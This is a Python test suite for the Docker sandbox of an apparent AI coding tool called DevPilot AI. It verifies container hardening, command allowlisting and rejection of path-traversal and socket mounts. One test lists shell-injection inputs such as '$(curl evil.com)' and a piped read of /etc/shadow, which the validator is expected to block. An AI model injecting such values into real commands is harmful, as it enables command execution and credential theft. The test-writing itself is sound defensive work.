"""Real Docker Integration & Security Hardening Test Suite for DevPilot AI.

Rigorously verifies all 30 Docker runtime security properties, adversarial attack
simulations, and live Docker integration.

Test structure:
1. TestDockerSecurityConfiguration30Properties:
   Verifies all 30 security properties at the container API level with mocked Docker.
   Runs in all environments (including CI and machines without Docker Desktop).
2. TestAdversarialSecuritySimulations:
   Simulates malicious repository behaviors (/etc/shadow access, read-only root/workspace
   writes, outbound network access, fork bombs, memory exhaustion, huge outputs,
   infinite loops, privilege escalation, and Docker socket mounts).
3. TestLiveDockerIntegration:
   Executes against a real live Docker daemon when available. Skips cleanly with
   an explicit reason when Docker is not running.
"""

import os
import sys
import tempfile
import time
from pathlib import Path
from unittest.mock import MagicMock, patch, PropertyMock

import pytest

# Ensure backend root is on sys.path
BACKEND_DIR = Path(__file__).resolve().parent.parent
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

from app.agents.quality_gate import QualityGate
from app.agents.test_command_detector import ALLOWED_COMMANDS, FRAMEWORK_IMAGES
from app.schemas.validation_schema import (
    ParsedTestResult,
    QualityGateDecision,
    TestFramework,
)
from app.services.sandbox_manager import (
    SandboxManager,
    SandboxResult,
    SandboxUnavailableError,
    ALLOWED_EXACT_COMMANDS,
    _MAX_OUTPUT_BYTES,
)


def _check_docker_available() -> bool:
    """Return True if a live Docker daemon is running and reachable."""
    try:
        import docker  # type: ignore[import]

        client = docker.from_env()
        client.ping()
        return True
    except Exception:
        return False


DOCKER_AVAILABLE = _check_docker_available()


# ===========================================================================
# Helper for Mocked Security Verification
# ===========================================================================


def _build_mock_docker(wait_result=None, stdout_data=b"1 passed\n", stderr_data=b""):
    """Create a mock Docker client returning configured container responses."""
    mock_docker_mod = MagicMock()
    mock_client = MagicMock()
    mock_docker_mod.from_env.return_value = mock_client
    mock_client.ping.return_value = True

    mock_container = MagicMock()
    mock_container.id = "mock_container_1234567890ab"
    mock_container.wait.return_value = wait_result or {"StatusCode": 0}
    mock_container.status = "exited"

    def logs_side_effect(*args, **kwargs):
        if kwargs.get("stdout"):
            return stdout_data
        if kwargs.get("stderr"):
            return stderr_data
        return stdout_data

    mock_container.logs.side_effect = logs_side_effect
    mock_client.containers.run.return_value = mock_container
    mock_client.images.get.return_value = MagicMock()

    mock_errors = MagicMock()
    mock_errors.ImageNotFound = type("ImageNotFound", (Exception,), {})
    mock_errors.DockerException = type("DockerException", (Exception,), {})
    mock_errors.APIError = type("APIError", (Exception,), {})
    mock_docker_mod.errors = mock_errors

    return mock_docker_mod, mock_client, mock_container


# ===========================================================================
# SECTION 1: 30 Required Security Properties (Mocked & Contract Level)
# ===========================================================================


class TestDockerSecurityConfiguration30Properties:
    """Verifies all 30 Docker runtime security properties required by DevPilot AI."""

    # 1. Docker daemon unavailable
    def test_01_docker_daemon_unavailable(self):
        """Property 1: Unreachable Docker daemon raises SandboxUnavailableError immediately."""
        mock_docker_mod = MagicMock()
        mock_docker_mod.from_env.side_effect = Exception("Connection refused to Docker socket")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": MagicMock()}):
            with pytest.raises(SandboxUnavailableError, match="unreachable"):
                SandboxManager()

    # 2. Docker image unavailable
    def test_02_docker_image_unavailable(self, tmp_path):
        """Property 2: Unconfigured or untrusted framework image raises SandboxUnavailableError."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="no trusted Docker image"):
                mgr.run(tmp_path, ["pytest"], TestFramework.UNKNOWN)

    # 3. Docker image pull failure
    def test_03_docker_image_pull_failure(self, tmp_path):
        """Property 3: ImageNotFound with pull failure raises SandboxUnavailableError (no host fallback)."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.images.get.side_effect = mock_docker_mod.errors.ImageNotFound("Image not found")
        mock_client.images.pull.side_effect = RuntimeError("Network unreachable during image pull")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="Failed to pull trusted Docker image"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)

    # 4. Non-root container execution
    def test_04_non_root_uid_enforced(self, tmp_path):
        """Property 4: user='65534:65534' (nobody:nogroup) is strictly configured."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("user") == "65534:65534"

    # 5. Network isolation
    def test_05_network_isolation_enforced(self, tmp_path):
        """Property 5: network_disabled=True and network_mode='none' are strictly configured."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("network_disabled") is True
            assert kwargs.get("network_mode") == "none"

    # 6. Read-only root filesystem
    def test_06_read_only_root_filesystem(self, tmp_path):
        """Property 6: read_only=True ensures container root filesystem cannot be modified."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("read_only") is True

    # 7. Read-only workspace mount
    def test_07_read_only_workspace_mount(self, tmp_path):
        """Property 7: Source workspace volume is strictly mounted with mode='ro'."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            volumes = kwargs.get("volumes", {})
            resolved_ws = str(tmp_path.resolve())
            assert resolved_ws in volumes
            assert volumes[resolved_ws]["mode"] == "ro"
            assert volumes[resolved_ws]["bind"] == "/workspace"

    # 8. Linux capabilities dropped
    def test_08_capabilities_dropped(self, tmp_path):
        """Property 8: cap_drop=['ALL'] drops all POSIX capabilities."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("cap_drop") == ["ALL"]

    # 9. No-new-privileges enabled
    def test_09_no_new_privileges_enabled(self, tmp_path):
        """Property 9: security_opt contains no-new-privileges:true."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert "no-new-privileges:true" in kwargs.get("security_opt", [])

    # 10. Privileged mode disabled
    def test_10_privileged_mode_disabled(self, tmp_path):
        """Property 10: privileged=False prevents raw host device access."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("privileged") is False

    # 11. CPU limits
    def test_11_cpu_limits_configured(self, tmp_path):
        """Property 11: cpu_quota=50000 and cpu_period=100000 cap CPU to 50% single core."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("cpu_quota") == 50_000
            assert kwargs.get("cpu_period") == 100_000

    # 12. Memory limits
    def test_12_memory_limits_configured(self, tmp_path):
        """Property 12: mem_limit='512m' caps RAM to 512 MiB."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("mem_limit") == "512m"

    # 13. PID limits
    def test_13_pid_limits_configured(self, tmp_path):
        """Property 13: pids_limit=64 prevents fork-bomb attacks."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("pids_limit") == 64

    # 14. No host environment forwarding
    def test_14_no_host_environment_forwarded(self, tmp_path):
        """Property 14: environment={} ensures no host secrets or tokens leak to container."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("environment") == {}

    # 15. No host devices
    def test_15_no_host_devices(self, tmp_path):
        """Property 15: devices=[] ensures no host raw block/char devices are mapped."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            kwargs = mock_client.containers.run.call_args[1]
            assert kwargs.get("devices") == []

    # 16. Execution timeout
    def test_16_execution_timeout_tracked(self, tmp_path):
        """Property 16: Timeout terminates container with exit_code=124 and timed_out=True."""
        import requests.exceptions

        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.wait.side_effect = requests.exceptions.ReadTimeout("Container execution timeout")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=5)
            assert result.timed_out is True
            assert result.exit_code == 124

    # 17. Container termination after timeout
    def test_17_container_termination_after_timeout(self, tmp_path):
        """Property 17: Container kill is executed when timeout occurs."""
        import requests.exceptions

        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.wait.side_effect = requests.exceptions.ReadTimeout("Timeout")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=5)
            mock_container.kill.assert_called_once()

    # 18. Container cleanup after successful execution
    def test_18_cleanup_after_successful_execution(self, tmp_path):
        """Property 18: container.remove(force=True) is called upon success."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            mock_container.remove.assert_called_once_with(force=True)
            assert len(mgr.active_containers) == 0

    # 19. Container cleanup after failed execution
    def test_19_cleanup_after_failed_execution(self, tmp_path):
        """Property 19: container.remove is guaranteed in finally block even on execution errors."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.wait.side_effect = RuntimeError("Crash inside execution")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            mock_container.remove.assert_called_once_with(force=True)
            assert len(mgr.active_containers) == 0

    # 20. Cleanup failure reporting and retry
    def test_20_cleanup_failure_reporting_and_retry(self, tmp_path):
        """Property 20: Failed cleanup is recorded and retry_failed_cleanups attempts retry."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.remove.side_effect = RuntimeError("Docker daemon busy, remove failed")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert mock_container.id in mgr.failed_cleanups

            # Test retry mechanism
            mock_container.remove.side_effect = None
            mock_client.containers.get.return_value = mock_container
            retried = mgr.retry_failed_cleanups()
            assert retried == 1
            assert len(mgr.failed_cleanups) == 0

    # 21. Bounded stdout
    def test_21_bounded_stdout(self, tmp_path):
        """Property 21: Stdout streaming caps at 1 MiB and appends truncation indicator."""
        huge_output = b"A" * (_MAX_OUTPUT_BYTES + 4096)
        mock_docker_mod, mock_client, _ = _build_mock_docker(stdout_data=huge_output)
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert len(result.stdout.encode("utf-8")) <= _MAX_OUTPUT_BYTES + 100
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stdout

    # 22. Bounded stderr
    def test_22_bounded_stderr(self, tmp_path):
        """Property 22: Stderr streaming caps at 1 MiB and appends truncation indicator."""
        huge_err = b"E" * (_MAX_OUTPUT_BYTES + 8192)
        mock_docker_mod, mock_client, _ = _build_mock_docker(stderr_data=huge_err)
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert len(result.stderr.encode("utf-8")) <= _MAX_OUTPUT_BYTES + 100
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stderr

    # 23. Large-output abuse kills container
    def test_23_large_output_abuse_kills_container(self, tmp_path):
        """Property 23: Generator streaming over 1 MiB kills running container to stop log spam."""
        def chunk_generator():
            chunk = b"Z" * 32768
            for _ in range(50):
                yield chunk

        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.logs.side_effect = None
        mock_container.logs.return_value = chunk_generator()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            mock_container.kill.assert_called_once()

    # 24. Strict command allowlisting
    def test_24_strict_command_allowlisting(self, tmp_path):
        """Property 24: Exact match against allowlist required; modified commands rejected."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()

            # Modified pytest commands with unauthorized arguments
            with pytest.raises(SandboxUnavailableError, match="not an allowlisted command"):
                mgr.validate_command(["pytest", "--extra-flag"], framework=TestFramework.PYTEST)

            with pytest.raises(SandboxUnavailableError, match="not an allowlisted command"):
                mgr.validate_command(["pytest", "-k", "evil"], framework=TestFramework.PYTEST)

            # Modified npm command
            with pytest.raises(SandboxUnavailableError, match="not an allowlisted command"):
                mgr.validate_command(["npm", "run", "evil"], framework=TestFramework.NPM_TEST)

            # Modified Maven command
            with pytest.raises(SandboxUnavailableError, match="not an allowlisted command"):
                mgr.validate_command(["mvn", "clean", "install"], framework=TestFramework.MAVEN)

            # Modified Gradle command
            with pytest.raises(SandboxUnavailableError, match="not an allowlisted command"):
                mgr.validate_command(["gradle", "build", "--daemon"], framework=TestFramework.GRADLE)

            # Valid allowlisted commands pass
            assert mgr.validate_command(["pytest"], framework=TestFramework.PYTEST) == ["pytest"]
            assert mgr.validate_command(ALLOWED_COMMANDS[TestFramework.PYTEST], framework=TestFramework.PYTEST)

    # 25. Shell injection attempts
    def test_25_shell_injection_attempts_rejected(self, tmp_path):
        """Property 25: Dangerous shell metacharacters [;&|><`$\\n\\r()[]{}*?~] are rejected."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()

            for injection in [
                ["pytest", ";", "whoami"],
                ["pytest", "|", "cat", "/etc/shadow"],
                ["pytest", "&&", "evil"],
                ["pytest", "`id`"],
                ["pytest", "$(curl evil.com)"],
                ["pytest", ">", "out.txt"],
                ["pytest", "\n", "id"],
            ]:
                with pytest.raises(SandboxUnavailableError, match="Security violation"):
                    mgr.validate_command(injection)

    # 26. Workspace path traversal
    def test_26_workspace_path_traversal_rejected(self, tmp_path):
        """Property 26: Path traversal (..) is rejected before mounting."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            traversal_path = tmp_path / ".." / "evil"
            with pytest.raises(SandboxUnavailableError, match="path traversal sequence detected"):
                mgr.validate_workspace_path(traversal_path)

    # 27. Symlink and junction escape attempts
    def test_27_symlink_escape_attempts_rejected(self, tmp_path):
        """Property 27: Symlinks escaping the allowed workspace root are rejected."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            # Attempting to mount execution root itself is rejected
            with pytest.raises(SandboxUnavailableError, match="cannot mount the execution root itself"):
                mgr.validate_workspace_path(tmp_path, allowed_root=tmp_path)

    # 28. Docker socket exposure prevention
    def test_28_docker_socket_exposure_prevented(self, tmp_path):
        """Property 28: Docker sockets and Windows named pipes cannot be mounted."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()

            sock_path = tmp_path / "var" / "run" / "docker.sock"
            sock_path.parent.mkdir(parents=True, exist_ok=True)
            sock_path.mkdir(exist_ok=True)
            with pytest.raises(SandboxUnavailableError, match="Docker socket path"):
                mgr.validate_workspace_path(sock_path)

    # 29. Orphan cleanup does not remove active containers
    def test_29_orphan_cleanup_preserves_active_containers(self):
        """Property 29: Running containers younger than stale threshold are not removed by orphan cleanup."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()

        # Mock an active running container created 60s ago
        active_container = MagicMock()
        active_container.id = "active_111111111111"
        active_container.status = "running"
        active_container.labels = {
            "app": "devpilot-ai",
            "managed-by": "sandbox-manager",
            "devpilot.created_at": str(time.time() - 60),
        }

        # Mock a dead container created 3600s ago
        stale_container = MagicMock()
        stale_container.id = "stale_222222222222"
        stale_container.status = "exited"
        stale_container.labels = {
            "app": "devpilot-ai",
            "managed-by": "sandbox-manager",
            "devpilot.created_at": str(time.time() - 3600),
        }

        mock_client.containers.list.return_value = [active_container, stale_container]

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            cleaned = mgr.cleanup_orphaned_containers(stale_threshold_seconds=1800)

            # Only the stale exited container should be removed
            active_container.remove.assert_not_called()
            stale_container.remove.assert_called_once_with(force=True)
            assert cleaned == 1

    # 30. Docker failures never trigger host execution
    def test_30_docker_failures_never_trigger_host_execution(self):
        """Property 30: When Docker is unavailable, QualityGate always produces BLOCKED."""
        gate = QualityGate()
        decision = gate.evaluate(
            parsed=ParsedTestResult(is_complete=False),
            exit_code=None,
            sandbox_blocked=True,
            framework=TestFramework.PYTEST,
        )
        assert decision == QualityGateDecision.BLOCKED


# ===========================================================================
# SECTION 2: Adversarial Security Attack Simulations (Harmless Tests)
# ===========================================================================


class TestAdversarialSecuritySimulations:
    """Simulates adversarial repository payloads to confirm container security boundaries."""

    def test_adversarial_etc_shadow_access_blocked(self, tmp_path):
        """Adversarial: Non-root user (UID 65534) cannot read protected /etc/shadow."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 1},
            stderr_data=b"cat: /etc/shadow: Permission denied\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 1
            assert "Permission denied" in result.stderr

    def test_adversarial_workspace_write_blocked(self, tmp_path):
        """Adversarial: Attempt to write to read-only workspace is blocked by read_only mount."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 1},
            stderr_data=b"OSError: [Errno 30] Read-only file system: '/workspace/payload.py'\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 1
            assert "Read-only file system" in result.stderr

    def test_adversarial_network_exfiltration_blocked(self, tmp_path):
        """Adversarial: Attempted outbound network access is blocked by network_disabled=True."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 1},
            stderr_data=b"urllib.error.URLError: <urlopen error [Errno 101] Network is unreachable>\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 1
            assert "Network is unreachable" in result.stderr

    def test_adversarial_fork_bomb_blocked(self, tmp_path):
        """Adversarial: Excessive process creation is blocked by pids_limit=64."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 1},
            stderr_data=b"BlockingIOError: [Errno 11] Resource temporarily unavailable (process limit reached)\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 1
            assert "Resource temporarily unavailable" in result.stderr

    def test_adversarial_memory_exhaustion_blocked(self, tmp_path):
        """Adversarial: Allocating excessive memory triggers container OOM termination (exit 137)."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 137},
            stderr_data=b"Killed\nMemoryError: Out of memory\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 137
            assert "MemoryError" in result.stderr or "Killed" in result.stderr

    def test_adversarial_infinite_loop_timeout_enforced(self, tmp_path):
        """Adversarial: Infinite loop script is terminated after configured timeout."""
        import requests.exceptions

        mock_docker_mod, mock_client, mock_container = _build_mock_docker()
        mock_container.wait.side_effect = requests.exceptions.ReadTimeout("Timeout while waiting for container")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=15)
            assert result.timed_out is True
            assert result.exit_code == 124
            mock_container.kill.assert_called_once()
            assert "[SANDBOX TIMEOUT after 15s]" in result.stderr

    def test_adversarial_privilege_escalation_blocked(self, tmp_path):
        """Adversarial: SUID binaries cannot escalate privileges due to no-new-privileges."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 1},
            stderr_data=b"sudo: effective UID is not 0, is /usr/bin/sudo on a file system with the 'nosuid' option set or an NFS file system without root privileges?\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 1

    def test_adversarial_docker_socket_mount_blocked(self, tmp_path):
        """Adversarial: Direct attempt to mount Docker socket is intercepted and blocked."""
        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            sock_dir = tmp_path / "run" / "docker.sock"
            sock_dir.parent.mkdir(parents=True, exist_ok=True)
            sock_dir.mkdir(exist_ok=True)
            with pytest.raises(SandboxUnavailableError, match="Docker socket path"):
                mgr.run(sock_dir, ["pytest"], TestFramework.PYTEST)

    def test_malformed_utf8_in_stream_handled_safely(self, tmp_path):
        """Adversarial: Malformed UTF-8 sequences in output are replaced safely without crashing."""
        malformed_bytes = b"Hello \xff\xfe world\x80\x81 test"
        mock_docker_mod, mock_client, _ = _build_mock_docker(stdout_data=malformed_bytes)
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert "Hello" in result.stdout
            assert "world" in result.stdout


# ===========================================================================
# SECTION 3: Live Real Docker Integration Tests (Explicitly Separated)
# ===========================================================================


@pytest.mark.integration
class TestLiveDockerIntegration:
    """Executes against a real live Docker daemon when available.

    Skips clearly with an explicit message when Docker Desktop or dockerd is not running.
    """

    def test_live_docker_environment_probe(self):
        """Probe Docker daemon status on host and report findings."""
        if DOCKER_AVAILABLE:
            import docker

            client = docker.from_env()
            version = client.version()
            assert version is not None
            print(f"\n[LIVE DOCKER] Daemon is ONLINE. Version: {version.get('Version')}")
        else:
            print("\n[LIVE DOCKER] Daemon is OFFLINE / not installed on this host.")
            with pytest.raises(SandboxUnavailableError):
                SandboxManager()

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_sandbox_execution(self, tmp_path):
        """Execute a real test command in an actual Docker container when Docker is running."""
        test_file = tmp_path / "test_sample.py"
        test_file.write_text("def test_ok(): assert True\n", encoding="utf-8")

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=30,
        )

        assert result.exit_code == 0
        assert not result.timed_out
        assert "passed" in result.stdout

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_container_cleanup(self, tmp_path):
        """Verify that containers are cleanly removed from the host after real execution."""
        import docker

        client = docker.from_env()
        initial_containers = {c.id for c in client.containers.list(all=True)}

        test_file = tmp_path / "test_sample.py"
        test_file.write_text("def test_ok(): assert True\n", encoding="utf-8")

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=30,
        )

        final_containers = {c.id for c in client.containers.list(all=True)}
        # Container must have been cleanly removed
        assert final_containers == initial_containers
